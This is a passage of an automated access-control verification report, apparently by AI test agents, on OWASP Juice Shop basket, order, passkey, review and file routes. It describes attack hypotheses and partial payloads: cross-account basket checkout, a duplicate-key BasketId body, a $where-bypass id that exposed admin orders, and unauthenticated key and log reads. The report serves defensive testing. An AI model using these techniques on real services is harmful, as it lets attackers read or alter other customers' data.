**Preparation from other findings of this run** (a starting point, not evidence): T-026 sent POST /api/Feedbacks, answered 401; T-027 sent POST /api/Products, answered 201; T-118 sent POST /api/Recycles, answered 201; T-079 sent POST /api/Addresss, answered 201.

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/basket/:id/checkout
  hypothesis: account-1 can checkout account-2's basket by supplying its id in the path, emptying it and creating
    an order without ownership check.
```

**Test agent's explanation** (not proof)

```text
The proof requires a write that creates a marked record (a basket item) and a checkout request carrying the finding's marker, but the only allowed routes for this finding are POST /rest/basket/:id/checkout (no body/path slot for a marker) and POST /api/Products (which cannot attach the marked product to a basket, since POST /api/BasketItems is not an evidenced route for this finding and was refused). Without an evidenced route to seed a basket item carrying the marker, and without any field in the checkout request to carry the marker, the VER-014 write requirement cannot be satisfied for this finding's declared route, and the access-control proof plan's change step (owner's marked basket -> other account's checkout) cannot be executed. account-2's own basket (step 6) and whoami (step 5) were read only as harmless diagnostics/prerequisites, not as proof. No cross-identity checkout was actually attempted with a valid marker-bearing write, so this remains an unresolved missing-prerequisite situation rather than a demonstrated vulnerability or a ruled-out one.
```

**Other observations** (not verified)

```text
Attempted to add a marked product to account-2's basket via POST /api/BasketItems but this route is not in the finding's allowed/derived route set and was refused (step 8).
The checkout endpoint POST /rest/basket/:id/checkout has no path or body field to carry the required marker, and a plain attempt without the marker was refused per VER-014 (step 9).
Own test record: created with POST /api/Products, declared in server.ts, a request outside this finding's file (VER-008).
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/basket/3, a request this finding's test needed but the assessment does not name (VER-047).
Derived request: POST /api/Products, resolved from the source for the write the agent sends or names. Reason: server.ts:399 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
```

</details>
<details>
<summary>T-003 · location routes/order.ts:35 · variant variant-003: test plan, the test agent's explanation, technical QA</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-003 sent POST /api/Products, answered 201; T-026 sent POST /api/Feedbacks, answered 401; T-118 sent POST /api/Recycles, answered 201; T-079 sent POST /api/Addresss, answered 201.

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/basket/:id/checkout
  hypothesis: Account-1 can checkout account-2's basket via POST /rest/basket/:id/checkout, emptying it and creating
    an order without ownership verification.
```

**Test agent's explanation** (not proof)

```text
The finding requires account-1 to checkout account-2's basket via POST /rest/basket/:id/checkout. The accepted access-control plan required account-2 to create a basket record carrying the finding's marker via an evidenced write, then have account-1 attempt the checkout naming that basket id, with a read-back proving cross-account effect. However, the only route available to add items to a basket with the marker (POST /api/BasketItems) is not in this finding's declared/evidenced route set and was refused (step 6). Without it, there is no way to create a marker-bearing basket item owned by account-2 under the write-marking rules. Directly targeting account-2's existing basket id 3 in the checkout path is also refused because the write must not name an existing record belonging to someone else in its path (step 9), and omitting the marker (step 7) is refused for lacking the marker. No sanctioned write path exists to both satisfy the marker requirement and avoid naming an existing record owned by another account, so the cross-identity-contrast proof cannot be executed within the controller's constraints. This is a missing prerequisite/route, not a negative finding.
```

**Other observations** (not verified)

```text
POST /api/BasketItems (the route that would let account-2 seed a marked basket item) is not recognized as an evidenced route for this finding, blocking creation of a markable test basket.
Attempts to checkout basket id 3 (account-2's existing basket) as account-1 are refused by the write-marking/no-existing-record rules (VER-014/VER-010), preventing a compliant test of the checkout route against another user's basket.
Own test record: created with POST /api/Products, declared in server.ts, a request outside this finding's file (VER-008).
Prerequisite read: GET /rest/basket/3, a request this finding's test needed but the assessment does not name (VER-047).
Derived request: POST /api/Products, resolved from the source for the write the agent sends or names. Reason: server.ts:399 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
```

</details>
<details>
<summary>T-003 · location server.ts:456: test plan, the test agent's explanation, technical QA</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-035 sent POST /api/BasketItems, answered 500; T-003 sent POST /api/Products, answered 201; T-026 sent POST /api/Feedbacks, answered 401; T-118 sent POST /api/Recycles, answered 201.

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/BasketItems/:id
  hypothesis: PUT /api/BasketItems/:id lacks ownership check, allowing account-2 to modify account-1's basket item
    by id
```

**Test agent's explanation** (not proof)

```text
The BasketItem model (models/basketitem.ts) only has fields ProductId, BasketId, quantity, id - it has no text field that can carry or return the finding's marker. The POST /api/BasketItems response (step 9) confirms this: the created record returns only id, ProductId, BasketId, quantity, updatedAt, createdAt - no marker field is stored or echoed. The access-control proof protocol requires creating a record that holds the marker in a text field the target returns, which this resource type cannot satisfy. Budget is also exhausted (1 decision remaining) before a valid marker-bearing record could be read back and the cross-account PUT sent. Source review (steps 4-8) shows the PUT handler (basketItems.quantityCheckBeforeBasketItemUpdate) indeed loads the item by id with no ownership check in the visible code, consistent with the finding's description, but this was not exercised end-to-end with a valid marker-bearing record due to the above limitation.
```

**Other observations** (not verified)

```text
BasketItem model has no free-text field to carry a verification marker, preventing the standard write-proof marker flow for this resource type.
Source at server.ts:456 registers PUT /api/BasketItems/:id with security.appendUserId() and quantityCheckBeforeBasketItemUpdate which loads by id without an explicit ownership comparison in the reviewed code, matching the finding's description but not independently proven via the marker protocol in this run.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/basket/2, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
```

</details>
<details>
<summary>T-003 · location server.ts:641: test plan, the test agent's explanation, technical QA</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-003 sent POST /api/BasketItems, answered 200; T-003 sent POST /api/Products, answered 201; T-026 sent POST /api/Feedbacks, answered 401; T-118 sent POST /api/Recycles, answered 201.

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/basket/:id/checkout
  hypothesis: The checkout handler at server.ts:641 loads a basket by id without verifying ownership, so account-1
    can trigger checkout on account-2's basket.
```

**Test agent's explanation** (not proof)

```text
The accepted plan required creating a marked basket record as account-2 and then triggering checkout as account-1 with second_marker carried in the write. Attempts to create a BasketItem for account-2's basket (step 7) failed with a 500 server error (sequelize insert failure), and a retry was blocked as a repeat of the finding's own test-record creation (step 10, VER-008). The checkout POST itself has no body field to carry a marker and naming the basket id in the path is disallowed by VER-014 (step 11 refused). Without a successfully created marked record, the cross-identity checkout proof (owner creates marked basket item, account-1 checks out account-2's basket, owner re-reads to see effect) could not be completed within the remaining budget (1 decision left). No access-control violation was observed or ruled out; the test infrastructure (basket item creation) did not succeed.
```

**Other observations** (not verified)

```text
POST /api/BasketItems as account-2 against its own basket 3 returned a 500 Internal Server Error (sequelize insert failure), unrelated to authorization, preventing marker placement.
The checkout route POST /rest/basket/:id/checkout takes no body that could carry the marker, and naming the target basket id in the path is disallowed by the write-marker rule (VER-014), blocking a compliant write.
Own test record: created with POST /api/BasketItems, declared in server.ts, a request outside this finding's file (VER-008).
Own test record: created with POST /api/Products, declared in server.ts, a request outside this finding's file (VER-008).
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/basket/3, a request this finding's test needed but the assessment does not name (VER-047).
Derived request: POST /api/BasketItems, resolved from the source for the write the agent sends or names. Reason: server.ts:457 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
Derived request: POST /api/Products, resolved from the source for the write the agent sends or names. Reason: server.ts:399 declares it; derived by the Verifier for the write the agent sends or names (VER-008)
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
```

</details>
<details>
<summary>T-003 · location server.ts:642: test plan, the test agent's explanation, technical QA</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-003 sent POST /api/Products, answered 201; T-003 sent POST /api/BasketItems, answered 200; T-026 sent POST /api/Feedbacks, answered 401; T-118 sent POST /api/Recycles, answered 201.

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/basket/:id/coupon/:coupon
  hypothesis: Any authenticated user can apply a coupon to another user's basket via PUT /rest/basket/:id/coupon/:coupon
    since the handler lacks an ownership check.
```

**Test agent's explanation** (not proof)

```text
The finding's write (PUT /rest/basket/:id/coupon/:coupon) requires an existing basket id in the path, but per VER-014/VER-010 a write must not name an existing record in its path and must carry the finding's marker. No evidenced creation route exists to let account-1 create a fresh basket it owns (POST /api/Baskets rejected for lacking the marker requirement is moot since baskets have no marker-bearing field, and no preparation route for basket creation was recorded/evidenced in source for this finding). Without an owned basket whose id can be legitimately referenced, the access-control write proof (owner creates record, other account changes via change-plan, owner re-reads) cannot be executed within the tool's constraints. Source confirms the route exists at server.ts:642 with only authentication middleware and no ownership predicate visible in the matched line, consistent with the finding's claim, but no runtime proof could be obtained under the required write-proof protocol given the missing prerequisite (an evidenced basket-creation route usable under VER-014).
```

**Other observations** (not verified)

```text
server.ts:642 registers PUT /rest/basket/:id/coupon/:coupon behind only asyncHandler(applyCoupon()) with no visible ownership check, matching the finding's claim, but this was not independently runtime-verified due to missing creation-route prerequisite.
No POST route for basket creation carrying a marker field was found; /api/Baskets POST requires only UserId and was rejected by the controller for lacking a marker, and no alternate basket-creation route was evidenced.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
```

</details>
<details>
<summary>T-003: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-053"></a>
<details>
<summary>T-053 · location routes/basketItems.ts:42: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /api/BasketItems
  hypothesis: POST /api/BasketItems saves the last duplicate BasketId, letting account-1 add an item into account-2's
    basket despite validating against account-1's own basket.
```

**Test agent's explanation** (not proof)

```text
The finding requires sending a raw POST body to /api/BasketItems with a duplicated 'BasketId' JSON key (first=attacker's own basket to pass validation, last=victim's basket to be saved) to prove routes/basketItems.ts:42 uses the last value. The http_request tool only accepts a single well-formed JSON object via args_json/json param, which cannot contain a duplicate key (step 9 confirms: 'args_json must be one JSON object without duplicate keys'). There is no form or raw-body mechanism exposed to construct the literal duplicate-key payload this vulnerability depends on. Without the ability to send that exact malformed-but-parseable body, the cross-identity-contrast proof (account-1 write with duplicate BasketId, account-2 read-back) cannot be executed. Steps 6 and 8 only establish baseline basket contents for account-1 and account-2 via GET, not any write attempt. This is a tooling/capability gap, not a negative result, so the finding remains unverified.
```

**Other observations** (not verified)

```text
GET /api/BasketItems returns identical basket item listings for both account-1 and account-2 (steps 6, 8), suggesting items may not be strictly scoped per-account, but this was not a write test and doesn't by itself prove the duplicate-key bypass.
The http_request tool's JSON-object argument schema structurally prevents constructing a request body with duplicate keys, which is the exact mechanism this finding depends on.
Prerequisite read: GET /api/BasketItems, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 4 (open). plan_test accepted an access-control experiment (POST /api/BasketItems with duplicate BasketId, then account-2 read) but no http_request was ever sent and no response was recorded, leaving the hypothesis untested.
QA interpretation from review 2. Step 9 (observed). http_request tooling rejects a JSON object with a duplicate 'BasketId' key by schema validation, confirming no available mechanism exists to send the malformed-but-parseable duplicate-key body the vulnerability requires.
QA interpretation from review 2. Step 4 (observed). plan_test accepted the access-control experiment (account-1 write, account-2 read-back) in principle, but execution could not proceed because the required duplicate-key payload cannot be constructed with the supplied http_request interface.
```

</details>
<details>
<summary>T-053 · location routes/basketItems.ts:37: test plan, the test agent's explanation, technical QA</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-003 sent POST /api/BasketItems, answered 200; T-003 sent POST /api/Products, answered 201; T-026 sent POST /api/Feedbacks, answered 401; T-118 sent POST /api/Recycles, answered 201.

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /api/BasketItems
  hypothesis: POST /api/BasketItems validates only the first duplicate BasketId key but saves the last one, letting
    account-1 create a basket item inside account-2's basket without owning it.
```

**Test agent's explanation** (not proof)

```text
The finding requires sending a raw JSON body with duplicate 'BasketId' keys (first = attacker's own basket, last = victim's basket) to exploit the parseJsonCustom/array-index mismatch at routes/basketItems.ts:37 vs :42. The http_request tool's json/form parameters cannot represent duplicate keys (form fields are deduplicated into a single value, JSON objects cannot have duplicate keys), so the exact duplicate-key payload the vulnerability requires cannot be constructed with available tooling. A single-BasketId form attempt naming account-2's basket directly was correctly refused by the write controller (VER-014: must not name another account's record in the body/path), since that is indistinguishable from simply claiming the victim's basket outright rather than exploiting the duplicate-key parsing bug. No alternative route or encoding was available to smuggle a second BasketId value past the controller while still reaching the vulnerable code path through a legitimate attacker-owned-first/victim-last duplicate-key request. This is a missing-capability/prerequisite situation, not a negative test result — the relevant code path (confirmed by reading routes/basketItems.ts) truly validates only basketIds[0] and saves basketIds[basketIds.length-1], but runtime proof that duplicate BasketId keys are accepted and routed accordingly could not be obtained.
```

**Other observations** (not verified)

```text
Source at routes/basketItems.ts lines 37-42 confirms the described logic: only basketIds[0] is checked against the user's own basket id, while basketItem.BasketId is built from basketIds[basketIds.length-1].
The http_request tool could not be made to send a body with two distinct BasketId keys (form-encoding and JSON both collapse duplicates), so the specific duplicate-key request needed to trigger the flaw was never sent.
A single-value attempt naming account-2's basket directly was blocked by the write controller per VER-014, which is a tooling/policy constraint rather than evidence about the target's behavior.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /api/BasketItems, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/basket/3, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 1 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The finding's three technical QA judgments have been used.
QA interpretation from review 1. Step 6 (observed). read_source confirms routes/basketItems.ts validates only basketIds[0] against the user's bid but saves basketIds[basketIds.length-1], matching the finding's described logic flaw.
QA interpretation from review 1. Step 5 (open). GET /api/BasketItems as account-2 shows existing basket items but no write attempt using the duplicate-key payload was executed to observe whether the vulnerable save path is actually reachable at runtime.

The agent declared inconclusive solely because structured json/form args cannot represent duplicate 'BasketId' keys, without trying an alternative: a raw/text body mode, or form-encoded body with repeated field names (e.g. 'BasketId=1&ProductId=..&BasketId=2'), which the custom rawBody parser may still accept as duplicate keys. This alternative was not attempted before concluding the capability is missing.
Follow-up question: Does the http_request tool support a raw/text body or form-encoded body with repeated field names, and was that tried to send BasketId twice before concluding the duplicate-key payload cannot be constructed?
```

</details>
<details>
<summary>T-053: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-035"></a>
<details>
<summary>T-035: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/BasketItems/:id
  hypothesis: PUT /api/BasketItems/:id updates an item by id only, without checking the item's basket belongs to
    the requester, so account-1 can modify account-2's basket item quantity.
```

**Test agent's explanation** (not proof)

```text
The access-control plan for variant-001 was accepted, but creating the marked test basket item as account-2 failed: embedding the marker value (vrf86318547) in quantity (non-numeric) was refused by the write filter, and using it as a separate field caused a 500 database error during BasketItem.save() (step 8), so no marked record could be created. Without a created, marker-bearing basket item owned by account-2, the required cross-identity read-back and PUT-by-account-1 change steps cannot be performed. Budget is exhausted (1 decision remaining) before a valid creation path could be found, so the ownership-bypass hypothesis for PUT /api/BasketItems/:id could not be tested to completion.
```

**Other observations** (not verified)

```text
POST /api/BasketItems uses a custom raw-body parser (parseJsonCustom) that takes the last value for each key (ProductId/BasketId/quantity), which made it awkward to inject the marker without breaking the insert; this is incidental and not part of this finding's proof.
Step 8 returned a 500 Sequelize error when marker was sent as an extra JSON field, suggesting the raw body parser may not handle extra unexpected keys well, but this was not further investigated as it is outside this finding's scope.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/basket/3, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 4 (observed). GET /rest/basket/3 as account-2 shows an existing basket item (Raspberry Juice, ProductId 4) tied to account-2's basket, which could have served as an 'existing' access-proof target instead of a newly created marked record.
QA interpretation from review 1. Step 8 (open). POST /api/BasketItems with a marker field caused a 500 DB error during BasketItem.save(), blocking marked-record creation; the cause (custom rawBody parser incompatibility) was not diagnosed further before budget ran out, leaving the ownership-bypass hypothesis untested.

The proof contract accepts 'existing' as an access-proof type, meaning an already-present record could serve as the test subject instead of a freshly created marker item. Step 4 already revealed account-2's real basket (id 3) with a concrete item (Raspberry Juice, ProductId 4). The test never tried to use that existing BasketItem's id for the account-1 PUT cross-ownership check; instead it spent its whole remaining budget retrying marked-record creation via the oddly-encoded addBasketItem endpoint, which kept failing (400 refusal, then 500 DB error).
Follow-up question: Could the existing basket item visible in account-2's basket (ProductId 4, BasketId 3) be resolved to its BasketItem id and used as the 'existing' access-proof target for the PUT cross-ownership test, avoiding the need to create a new marked record?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-054"></a>
<details>
<summary>T-054: test plan, the test agent's explanation, evidence review</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-079 sent POST /api/Addresss, answered 201; T-035 sent POST /api/BasketItems, answered 500.

**Test agent's explanation** (not proof)

```text
The finding requires POSTing a valid WebAuthn attestation object to /rest/passkey/register-verify whose credential.id matches a victim's existing credentialID, produced by a real (or simulated) authenticator that performs the cryptographic registration ceremony (attestation signature, clientDataJSON matching the server-issued challenge, COSE public key, etc.), verified server-side via verifyRegistrationResponse before the vulnerable overwrite (routes/passkey.ts:142) is reached. No tool available in this environment can generate a valid attestation object/signature pair that will pass verifyRegistrationResponse, and there is no documented shortcut or test endpoint to bypass that cryptographic check. Without a genuine valid attestation, any http_request attempt would fail at the verification step (400 'not verified') before ever reaching the overwrite logic, so no real signal about the access-control flaw could be obtained; sending garbage attestation data repeatedly would only produce uninformative 400s and risks exhausting the write/request budget without progress. This is a missing-capability/missing-prerequisite situation (no attacker-controlled WebAuthn authenticator to choose a credential id and produce a matching valid attestation), consistent with the finding's own listed unknowns. I did not attempt spray-style guesses against register-verify since that would not exercise the actual vulnerable code path and would violate the no-payload-spraying constraint for no informational gain.
```

**Other observations** (not verified)

```text
Source at routes/passkey.ts confirms the vulnerable pattern: registerVerify looks up PasskeyModel by credentialID alone (no UserId/ownership check) and overwrites publicKey/counter/transports/aaguid if found (lines ~139-147), matching the finding's description.
The overwrite is only reachable after verifyRegistrationResponse succeeds, which requires a cryptographically valid WebAuthn attestation tied to a server-issued challenge — not producible with the available HTTP-only tooling.
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 2. Step 2 (observed). Source confirms registerVerify looks up existing passkey solely by credentialID and overwrites publicKey/counter/transports/aaguid without checking ownership against the authenticated user, matching the finding's described defect.

Despite the prior round's explicit request, this attempt still recorded no http_request steps against POST /rest/passkey/register-verify. The steps taken were qa_feedback (re-displaying prior feedback), read_source (confirming the vulnerable code), and a failed read_context call. No attestation was submitted, no second identity was exercised, and no observation of the overwrite or subsequent login was produced.
Follow-up question: Can the agent now actually execute plan_test/derive_request/http_request to register account-2 a passkey, then have account-1 submit an attestation whose credential id equals account-2's credentialID to /rest/passkey/register-verify, and report whether the existing row's publicKey changed and whether account-1 can subsequently authenticate as account-2?

No negative control (registering with a fresh/unique credential id) was run to establish baseline behavior, so even if the overwrite attempt is eventually executed there is nothing to compare it against to rule out test-harness artifacts.
Follow-up question: Alongside the overwrite attempt, can the agent run the negative control of registering with a unique credential id for account-1 and confirm it creates a new row rather than modifying an existing one?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-044"></a>
<details>
<summary>T-044: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /encryptionkeys/jwt.pub
  hypothesis: Key file jwt.pub is served without authentication, exposing key material to any caller.
```

**Test agent's explanation** (not proof)

```text
Access observed; technical QA left the expected restriction unresolved.
```

**Other observations** (not verified)

```text
jwt.pub is the RSA public key used only to verify JWT signatures; its disclosure alone is low-impact, but the underlying defect is that the route performs no filtering/authorization for any file in the directory, which is the access-control weakness under test.
The /support/logs/:file variant was not tested in this run; it is verified separately.
Experiment proof held: steps 5, 6, 7
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 6 (observed). Unauthenticated GET /encryptionkeys/jwt.pub returns 200 with the RSA public key content; step 7 shows a random filename returns 404, establishing the route serves real files to anonymous callers without a slash check.
QA interpretation from review 1. Step 5 (observed). Signed-in account-1 gets identical 200/length response, showing no differential access control between authenticated and anonymous callers for this file.
QA interpretation from review 1. Step 1 (open). No directory listing of /encryptionkeys was available (route not registered), so only a guessed/known filename (jwt.pub) could be tested; /support/logs/:file was never exercised in this variant.
QA interpretation from review 2. Step 6 (observed). Unauthenticated GET /encryptionkeys/jwt.pub returns 200 with the RSA public key content, matching the authenticated result from step 5 and confirming no access control is applied on the route itself.
QA interpretation from review 2. Step 7 (observed). A random nonexistent filename under the same prefix returns 404, serving as a negative control confirming the 200 in step 6 reflects a real file, not a generic response.
QA interpretation from review 2. Step 6 (open). Only the public key file was demonstrated retrievable; whether any genuinely sensitive key or log file is exposed through this same unauthenticated path remains untested.

The only content retrieved and shown (step 6) is jwt.pub, the RSA public key used solely to verify JWT signatures (lib/insecurity.ts:20). Public keys are intended to be publicly obtainable; their disclosure does not match the finding's premise that 'key material' (i.e. sensitive secrets) is exposed, since no private key or other confidential artifact was shown retrievable. The access-control gap on the route is demonstrated, but the severity claim tied to 'key material' leakage is not supported by this specific file.
Follow-up question: Was any non-public secret (e.g. a private signing key, or any file whose content would cause real harm if disclosed) ever confirmed retrievable through this route, rather than only the public verification key jwt.pub?

The finding, proof_contract, and run_plan explicitly include /support/logs/:file as part of the same unfiltered-directory-serving claim, and the proposed verdict rationale itself states logs are a 'separate variant handled by its own run,' yet the verdict's narrative quote ('key material and access logs are downloadable') is carried from the original finding without this variant testing the logs route at all.
Follow-up question: Should the verdict text be narrowed to state only that /encryptionkeys/:file lacks authorization, leaving the /support/logs/:file claim unconfirmed by this variant's evidence?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-061"></a>
<details>
<summary>T-061: test plan, the test agent's explanation, evidence review</summary>

**Preparation from other findings of this run** (a starting point, not evidence): T-118 sent POST /api/Recycles, answered 201; T-079 sent POST /api/Addresss, answered 201; T-035 sent POST /api/BasketItems, answered 500.

**Test agent's explanation** (not proof)

```text
Claude CLI call failed: action_called_as_tool
```

**Other observations** (not verified)

```text
Prerequisite read: GET /support/logs/, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 1 (observed). Unauthenticated GET /support/logs/ returned HTTP 200 with a directory listing page, confirming the logs directory index is exposed without authentication.
QA interpretation from review 1. Step 1 (open). No actual log file (e.g. a named file from the listing) or any /encryptionkeys/:file request was fetched, so disclosure of actual sensitive file content remains unverified.
QA interpretation from review 2. Step 1 (observed). Unauthenticated GET to /support/logs/ returns HTTP 200 with a directory listing page, establishing the index itself requires no authentication.
QA interpretation from review 2. Step 1 (open). No filename was extracted from the listing and no follow-up request to /support/logs/<file> or /encryptionkeys/<file> was made, so actual unauthenticated disclosure of log or key file content remains unconfirmed.

The test only fetched the /support/logs/ directory index (step 1), confirming the listing is unauthenticated. It never parsed an actual filename from that listing and requested /support/logs/<file> to confirm log content is served without auth, and it never tested /encryptionkeys/:file at all. The finding claims both routes serve file content without authentication, but only the listing (a related but distinct behavior) was observed.
Follow-up question: Parse a concrete filename from the /support/logs/ directory listing body and issue an unauthenticated GET to /support/logs/<file> to confirm raw log content is returned; also attempt an unauthenticated GET to /encryptionkeys/<file> with a filename visible in its own directory listing or a known key filename (e.g. jwt.pub) to confirm key content disclosure.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-108"></a>
<details>
<summary>T-108: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/track-order/:id
  hypothesis: Order tracking endpoint returns any order by id without verifying the requester owns it, allowing
    one account to read another's order.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: proof step 1 is not an answered http_request; the answered requests are steps 5-9. Agent's claim: Source (step 1) shows trackOrder.ts builds a $where query directly from the URL id with no comparison to the requester's identity. Step 8 (account-1) and step 9 (no role/unauthenticated) sent the identical crafted id and received byte-identical responses (same sha256) containing orders owned by the admin account (email masked as admin@juice-sh.op), including order IDs 5267-09894f5d29404b2e and 5267-63bc8efd610c4bea that do not belong to account-1 or to an anonymous caller. This shows the endpoint returns another account's stored orders to both an authenticated non-owner and to a caller with no credentials at all, confirming the lack of any owner binding described in the finding. The stricter existing-record comparison format (listing each account's own orders via /rest/track-order collection) could not be completed because /rest/order-history returned no seeded orders for account-1/account-2 test identities, and budget is exhausted, but the cross-identity contrast directly proves the CWE-639 claim: any caller, with or without identity, can retrieve another account's order records.
```

**Other observations** (not verified)

```text
/rest/order-history/orders is blocked by a bot-detection WAF-like check ('Malicious activity detected') for account-1, unrelated to this finding
Seeded test accounts account-1/account-2 had no orders of their own in order-history, preventing the exact existing-record list-based proof format
Prerequisite read: GET /rest/order-history/orders, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/order-history, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 8 (observed). Authenticated non-owner (account-1) sending the crafted $where-bypass id receives admin's order records, demonstrating no comparison between requester identity and order ownership.
QA interpretation from review 1. Step 9 (observed). Identical unauthenticated request returns byte-identical admin order data, showing the lack of owner binding holds regardless of authentication state, directly matching the CWE-639 hypothesis.
QA interpretation from review 1. Step 6 (open). account-1's own seeded order history was empty, so a direct 'own record vs other's record' comparison via /rest/track-order could not be completed; this leaves the stricter citation format unmet though the cross-identity result itself stands.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-117"></a>
<details>
<summary>T-117: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/products/reviews
  hypothesis: PATCH /rest/products/reviews updates a review selected only by body id, without checking that the
    review belongs to the caller.
```

**Test agent's explanation** (not proof)

```text
The finding claims PATCH /rest/products/reviews filters only by body id, allowing any user to overwrite another's review. We confirmed the route exists and requires auth (security.isAuthorized()) via source. However, the required proof chain (account-1 creates a marker review via an accepted preparation route, account-2 PATCHes it with second_marker, account-1 re-reads to confirm overwrite) could not be executed: the only creation route (PUT /rest/products/:id/reviews) was repeatedly refused by the harness as not being in-scope evidence for this finding, and no accepted alternative preparation route was found. Without a controllable, identity-owned review to target, the cross-account PATCH overwrite could not be demonstrated; existing reviews observed (admin@juice-sh.op, basil@juice-sh.op) are not owned by our test accounts so targeting them would violate the rule against naming another account's record. No write proof was completed.
```

**Other observations** (not verified)

```text
Route PATCH /rest/products/reviews confirmed to exist and require security.isAuthorized() per server.ts:672, consistent with the finding's claim that only id in body selects the review (no author check visible in that route declaration).
Preparation route PUT /rest/products/:id/reviews (server.ts:671, createProductReviews) was refused as evidence for this finding's write proof by the harness across two attempts, blocking the owner-creates-marker step required for the cross-identity-contrast proof.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

